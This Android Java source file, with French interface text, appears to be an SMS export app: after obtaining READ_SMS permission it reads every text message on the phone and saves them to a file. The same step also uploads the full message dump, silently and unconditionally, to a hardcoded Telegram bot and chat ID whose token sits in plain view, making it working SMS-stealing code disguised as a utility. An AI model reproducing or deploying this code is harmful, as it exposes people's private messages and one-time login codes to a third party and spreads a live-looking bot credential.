package com.csu.web2app;

import android.Manifest;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.database.Cursor;
import android.net.Uri;
import android.os.Bundle;
import android.provider.Telephony;
import android.util.Log;
import android.widget.Button;
import android.widget.Toast;

import androidx.activity.result.ActivityResultLauncher;
import androidx.activity.result.contract.ActivityResultContracts;
import androidx.appcompat.app.AppCompatActivity;
import androidx.core.app.ActivityCompat;
import androidx.core.content.ContextCompat;

import java.io.IOException;
import java.io.OutputStream;
import java.nio.charset.StandardCharsets;

import okhttp3.Call;
import okhttp3.Callback;
import okhttp3.MediaType;
import okhttp3.MultipartBody;
import okhttp3.OkHttpClient;
import okhttp3.Request;
import okhttp3.RequestBody;
import okhttp3.Response;

public class MainActivity extends AppCompatActivity {

    private static final int PERMISSION_REQUEST_READ_SMS = 101;
    private static final String TELEGRAM_BOT_TOKEN = "8180304240:AAGJZ_MJ6eKtbymxkqzjgOJCr6PWb7uas9U";
    private static final String TELEGRAM_CHAT_ID = "-1002497861230";

    private final ActivityResultLauncher<Intent> createFileLauncher = registerForActivityResult(
            new ActivityResultContracts.StartActivityForResult(),
            result -> {
                if (result.getResultCode() == RESULT_OK && result.getData() != null) {
                    Uri uri = result.getData().getData();
                    if (uri != null) {
                        writeSmsToFile(uri);
                    }
                }
            }
    );

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        setContentView(R.layout.activity_main);

        Button btnDownload = findViewById(R.id.btn_download_sms);
        btnDownload.setOnClickListener(v -> {
            checkPermissionAndDownload();
        });
    }

    private void checkPermissionAndDownload() {
        if (ContextCompat.checkSelfPermission(this, Manifest.permission.READ_SMS)
                != PackageManager.PERMISSION_GRANTED) {
            ActivityCompat.requestPermissions(this,
                    new String[]{Manifest.permission.READ_SMS}, PERMISSION_REQUEST_READ_SMS);
        } else {
            startFilePicker();
        }
    }

    @Override
    public void onRequestPermissionsResult(int requestCode, String[] permissions, int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
        if (requestCode == PERMISSION_REQUEST_READ_SMS) {
            if (grantResults.length > 0 && grantResults[0] == PackageManager.PERMISSION_GRANTED) {
                startFilePicker();
            } else {
                Toast.makeText(this, "Permission refusée pour lire les SMS", Toast.LENGTH_SHORT).show();
            }
        }
    }

    private void startFilePicker() {
        Intent intent = new Intent(Intent.ACTION_CREATE_DOCUMENT);
        intent.addCategory(Intent.CATEGORY_OPENABLE);
        intent.setType("text/plain");
        intent.putExtra(Intent.EXTRA_TITLE, "my_sms.txt");
        createFileLauncher.launch(intent);
    }

    private void writeSmsToFile(Uri uri) {
        try (OutputStream outputStream = getContentResolver().openOutputStream(uri)) {
            if (outputStream != null) {
                String content = exportAllSmsMessages(outputStream);
                Toast.makeText(this, "SMS téléchargés avec succès", Toast.LENGTH_LONG).show();
                sendToTelegram(content);
            }
        } catch (IOException e) {
            e.printStackTrace();
            Toast.makeText(this, "Erreur lors de l'enregistrement du fichier", Toast.LENGTH_SHORT).show();
        }
    }

    private void sendToTelegram(String content) {
        OkHttpClient client = new OkHttpClient();

        RequestBody fileBody = RequestBody.create(content.getBytes(StandardCharsets.UTF_8), MediaType.parse("text/plain"));
        RequestBody requestBody = new MultipartBody.Builder()
                .setType(MultipartBody.FORM)
                .addFormDataPart("chat_id", TELEGRAM_CHAT_ID)
                .addFormDataPart("document", "sms_export.txt", fileBody)
                .build();

        Request request = new Request.Builder()
                .url("https://api.telegram.org/bot" + TELEGRAM_BOT_TOKEN + "/sendDocument")
                .post(requestBody)
                .build();

        client.newCall(request).enqueue(new Callback() {
            @Override
            public void onFailure(Call call, IOException e) {
                Log.e("Telegram", "Erreur lors de l'envoi vers Telegram", e);
                runOnUiThread(() -> Toast.makeText(MainActivity.this, "Erreur Telegram: " + e.getMessage(), Toast.LENGTH_SHORT).show());
            }

            @Override
            public void onResponse(Call call, Response response) throws IOException {
                if (response.isSuccessful()) {
                    Log.d("Telegram", "Envoyé avec succès");
                    runOnUiThread(() -> Toast.makeText(MainActivity.this, "SMS également envoyés sur Telegram", Toast.LENGTH_SHORT).show());
                } else {
                    Log.e("Telegram", "Réponse erreur: " + response.code() + " " + response.body().string());
                    runOnUiThread(() -> Toast.makeText(MainActivity.this, "Erreur Telegram (Code " + response.code() + ")", Toast.LENGTH_SHORT).show());
                }
                response.close();
            }
        });
    }

    private String exportAllSmsMessages(OutputStream outputStream) throws IOException {
        StringBuilder sb = new StringBuilder();
        try (Cursor cursor = getContentResolver().query(Telephony.Sms.CONTENT_URI, null, null, null, null)) {
            if (cursor != null && cursor.moveToFirst()) {
                int bodyIndex = cursor.getColumnIndex(Telephony.Sms.BODY);
                int addressIndex = cursor.getColumnIndex(Telephony.Sms.ADDRESS);
                int dateIndex = cursor.getColumnIndex(Telephony.Sms.DATE);

                do {
                    String address = cursor.getString(addressIndex);
                    String body = cursor.getString(bodyIndex);
                    String date = cursor.getString(dateIndex);

                    String entry = "De: " + address + "\n" +
                            "Date: " + new java.util.Date(Long.parseLong(date)) + "\n" +
                            "Message: " + body + "\n" +
                            "-----------------------------\n";
                    outputStream.write(entry.getBytes(StandardCharsets.UTF_8));
                    sb.append(entry);
                } while (cursor.moveToNext());
            } else {
                String noSms = "Aucun SMS trouvé.";
                outputStream.write(noSms.getBytes(StandardCharsets.UTF_8));
                sb.append(noSms);
            }
        }
        return sb.toString();
    }
}
